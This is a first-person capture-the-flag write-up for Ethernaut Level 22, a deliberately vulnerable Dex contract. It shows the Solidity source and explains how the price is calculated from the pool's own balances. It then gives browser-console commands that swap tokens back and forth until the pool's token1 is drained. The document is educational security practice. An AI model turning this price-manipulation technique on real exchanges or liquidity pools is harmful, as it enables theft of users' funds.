# Ethernaut Level 22 --- Dex

## Introduction

**Dex** is Level 22 of OpenZeppelin's Ethernaut Web3 CTF.

The goal of this level is to **take all of at least one token out of the
Dex contract**.

When I first went through the source code, I noticed that the
`getSwapPrice()` function finds the price using only the token balances
of the Dex itself:

``` solidity
return ((amount * IERC20(to).balanceOf(address(this))) / IERC20(from).balanceOf(address(this)));
```

So the price only depends on how many tokens the Dex has. And every time
I swap, those numbers change.

I thought that if I keep swapping all my tokens back and forth, the price
would keep getting better for me, and in the end I could empty one side
of the Dex.

------------------------------------------------------------------------

## Objective

The goal is to make the Dex's balance of `token1` or `token2` become `0`.

At the start:

``` text
Player token1 = 10
Player token2 = 10
Dex    token1 = 100
Dex    token2 = 100
```

I needed to reach:

``` text
Dex token1 = 0   (or Dex token2 = 0)
```

------------------------------------------------------------------------

## 1. Going Through the Dex Contract

I first went through the source code given by Ethernaut.

``` solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "openzeppelin-contracts-08/token/ERC20/IERC20.sol";
import "openzeppelin-contracts-08/token/ERC20/ERC20.sol";
import "openzeppelin-contracts-08/access/Ownable.sol";

contract Dex is Ownable {
    address public token1;
    address public token2;

    constructor() {}

    function setTokens(address _token1, address _token2) public onlyOwner {
        token1 = _token1;
        token2 = _token2;
    }

    function addLiquidity(address token_address, uint256 amount) public onlyOwner {
        IERC20(token_address).transferFrom(msg.sender, address(this), amount);
    }

    function swap(address from, address to, uint256 amount) public {
        require((from == token1 && to == token2) || (from == token2 && to == token1), "Invalid tokens");
        require(IERC20(from).balanceOf(msg.sender) >= amount, "Not enough to swap");
        uint256 swapAmount = getSwapPrice(from, to, amount);
        IERC20(from).transferFrom(msg.sender, address(this), amount);
        IERC20(to).approve(address(this), swapAmount);
        IERC20(to).transferFrom(address(this), msg.sender, swapAmount);
    }

    function getSwapPrice(address from, address to, uint256 amount) public view returns (uint256) {
        return ((amount * IERC20(to).balanceOf(address(this))) / IERC20(from).balanceOf(address(this)));
    }

    function approve(address spender, uint256 amount) public {
        SwappableToken(token1).approve(msg.sender, spender, amount);
        SwappableToken(token2).approve(msg.sender, spender, amount);
    }

    function balanceOf(address token, address account) public view returns (uint256) {
        return IERC20(token).balanceOf(account);
    }
}

contract SwappableToken is ERC20 {
    address private _dex;

    constructor(address dexInstance, string memory name, string memory symbol, uint256 initialSupply)
        ERC20(name, symbol)
    {
        _mint(msg.sender, initialSupply);
        _dex = dexInstance;
    }

    function approve(address owner, address spender, uint256 amount) public {
        require(owner != _dex, "InvalidApprover");
        super._approve(owner, spender, amount);
    }
}
```

### Understanding the State Variables

``` solidity
address public token1;
address public token2;
```

-   `token1` and `token2` store the addresses of the two tokens that can
    be swapped in this Dex.
-   Both are `public`, so Solidity makes getter functions for them. I can
    get the addresses using `contract.token1()` and `contract.token2()`.

### Understanding setTokens() and addLiquidity()

``` solidity
function setTokens(address _token1, address _token2) public onlyOwner {
    token1 = _token1;
    token2 = _token2;
}

function addLiquidity(address token_address, uint256 amount) public onlyOwner {
    IERC20(token_address).transferFrom(msg.sender, address(this), amount);
}
```

Both functions have `onlyOwner`, so I can't call them.

Ethernaut uses them while setting up the level, to set the two tokens and
give the Dex `100` of each.

### Understanding the swap() Function

``` solidity
function swap(address from, address to, uint256 amount) public {
    require((from == token1 && to == token2) || (from == token2 && to == token1), "Invalid tokens");
    require(IERC20(from).balanceOf(msg.sender) >= amount, "Not enough to swap");
    uint256 swapAmount = getSwapPrice(from, to, amount);
    IERC20(from).transferFrom(msg.sender, address(this), amount);
    IERC20(to).approve(address(this), swapAmount);
    IERC20(to).transferFrom(address(this), msg.sender, swapAmount);
}
```

This function lets anyone swap one token for the other.

1.  The first `require` checks that I'm only swapping between `token1`
    and `token2`.
2.  The second `require` checks that I actually have the `amount` I want
    to swap.
3.  `getSwapPrice()` finds how many `to` tokens I will get.
4.  The Dex takes my `from` tokens using `transferFrom()`.
5.  The Dex sends me `swapAmount` of the `to` token.

One thing to note here:

``` solidity
IERC20(from).transferFrom(msg.sender, address(this), amount);
```

Since the Dex uses `transferFrom()`, I have to approve the Dex first.
If I don't, the swap will fail.

### Understanding the getSwapPrice() Function

``` solidity
function getSwapPrice(address from, address to, uint256 amount) public view returns (uint256) {
    return ((amount * IERC20(to).balanceOf(address(this))) / IERC20(from).balanceOf(address(this)));
}
```

The formula is:

``` text
swapAmount = (amount * Dex balance of to) / Dex balance of from
```

At the start, both balances are `100`, so if I swap `10 token1`:

``` text
(10 * 100) / 100 = 10 token2
```

### Understanding the approve() Function

``` solidity
function approve(address spender, uint256 amount) public {
    SwappableToken(token1).approve(msg.sender, spender, amount);
    SwappableToken(token2).approve(msg.sender, spender, amount);
}
```

This is a helper function. It lets `spender` use `amount` of both my
tokens.

It calls the `approve(owner, spender, amount)` function in
`SwappableToken`, with `msg.sender` (me) as the owner. The only check is
that the owner can't be the Dex:

``` solidity
require(owner != _dex, "InvalidApprover");
```

I will use this to let the Dex take my tokens when I swap.

### The Main Vulnerability

The problem is in `getSwapPrice()`.

The price comes only from the Dex's own balances, and I can change those
balances just by swapping.

1.  **No outside price.** The Dex doesn't check the real price anywhere.
    It just divides its two balances.
2.  **Rounding down.** Solidity has no decimals, so the answer always
    gets rounded down. This makes the numbers a little uneven, but it
    doesn't stop the attack.

The price is found **before** my tokens are added to the Dex. So every
time I swap all my tokens, the Dex ends up with less of the token I got,
and the next swap the other way gives me even more. After each round, I
have more tokens and the Dex has less.

------------------------------------------------------------------------

## 2. Finding the Exploit

Once I saw that the price only depends on the Dex's balances, I tried
swapping all my tokens back and forth.

My plan was:

-   Swap all my `token1` for `token2`.
-   Swap all my `token2` back for `token1`.
-   Keep doing this, always swapping everything I have.

I wrote down the balances after every swap:

| Stage   | Swap         | Player token1 | Player token2 | Dex token1 | Dex token2 |
|---------|--------------|---------------|---------------|------------|------------|
| Initial | ---          | 10            | 10            | 100        | 100        |
| Swap 1  | 10 t1 → t2   | 0             | 20            | 110        | 90         |
| Swap 2  | 20 t2 → t1   | 24            | 0             | 86         | 110        |
| Swap 3  | 24 t1 → t2   | 0             | 30            | 110        | 80         |
| Swap 4  | 30 t2 → t1   | 41            | 0             | 69         | 110        |
| Swap 5  | 41 t1 → t2   | 0             | 65            | 110        | 45         |
| Swap 6  | 45 t2 → t1   | 110           | 20            | 0          | 90         |

My tokens kept going up: `20 → 24 → 30 → 41 → 65`.

### The Last Swap

Before Swap 6, I have `65 token2`, and the Dex has `110 token1` and
`45 token2`.

If I swap all `65 token2`:

``` text
(65 * 110) / 45 = 158 token1
```

But the Dex only has `110 token1`, so the transfer fails and the whole
transaction reverts.

So I needed to find how much `token2` gives exactly `110 token1`:

``` text
(x * 110) / 45 = 110
x = 45
```

Swapping `45 token2` gives:

``` text
(45 * 110) / 45 = 110 token1
```

This takes all the `token1` from the Dex.

------------------------------------------------------------------------

## 3. Preparing the Attack

I didn't need an attack contract for this level. I did everything from
the browser console.

### Getting the Token Addresses

``` javascript
const t1 = await contract.token1()
const t2 = await contract.token2()
```

This saves both token addresses so I can use them in `swap()`.

### Approving the Dex

``` javascript
await contract.approve(contract.address, 1000)
```

This calls the Dex's `approve()` function and lets the Dex
(`contract.address`) use `1000` of both my tokens.

I used `1000` so I don't have to approve again before every swap.

------------------------------------------------------------------------

## 4. Executing the Attack

Now let's go through every swap.

At the start:

``` text
Player token1 = 10    Dex token1 = 100
Player token2 = 10    Dex token2 = 100
```

### Step 1: Swap 10 token1 → token2

``` javascript
await contract.swap(t1, t2, 10)
```

``` text
(10 * 100) / 100 = 10 token2
```

``` text
Player token1 = 0     Dex token1 = 110
Player token2 = 20    Dex token2 = 90
```

### Step 2: Swap 20 token2 → token1

``` javascript
await contract.swap(t2, t1, 20)
```

``` text
(20 * 110) / 90 = 24.44 → 24 token1
```

``` text
Player token1 = 24    Dex token1 = 86
Player token2 = 0     Dex token2 = 110
```

### Step 3: Swap 24 token1 → token2

``` javascript
await contract.swap(t1, t2, 24)
```

``` text
(24 * 110) / 86 = 30.69 → 30 token2
```

``` text
Player token1 = 0     Dex token1 = 110
Player token2 = 30    Dex token2 = 80
```

### Step 4: Swap 30 token2 → token1

``` javascript
await contract.swap(t2, t1, 30)
```

``` text
(30 * 110) / 80 = 41.25 → 41 token1
```

``` text
Player token1 = 41    Dex token1 = 69
Player token2 = 0     Dex token2 = 110
```

### Step 5: Swap 41 token1 → token2

``` javascript
await contract.swap(t1, t2, 41)
```

``` text
(41 * 110) / 69 = 65.36 → 65 token2
```

``` text
Player token1 = 0     Dex token1 = 110
Player token2 = 65    Dex token2 = 45
```

### Step 6: Swap 45 token2 → token1

``` javascript
await contract.swap(t2, t1, 45)
```

``` text
(45 * 110) / 45 = 110 token1
```

``` text
Player token1 = 110   Dex token1 = 0
Player token2 = 20    Dex token2 = 90
```

The Dex has no `token1` left. The attack worked.

------------------------------------------------------------------------

## 5. Verifying the Final State

After the attack, I checked the Dex's `token1` balance:

``` javascript
(await contract.balanceOf(t1, contract.address)).toString()
```

Expected result:

``` text
"0"
```

I also checked my own balance:

``` javascript
(await contract.balanceOf(t1, player)).toString()
```

Expected result:

``` text
"110"
```

All the `token1` is out of the Dex.

## Level 22 --- Completed ✅
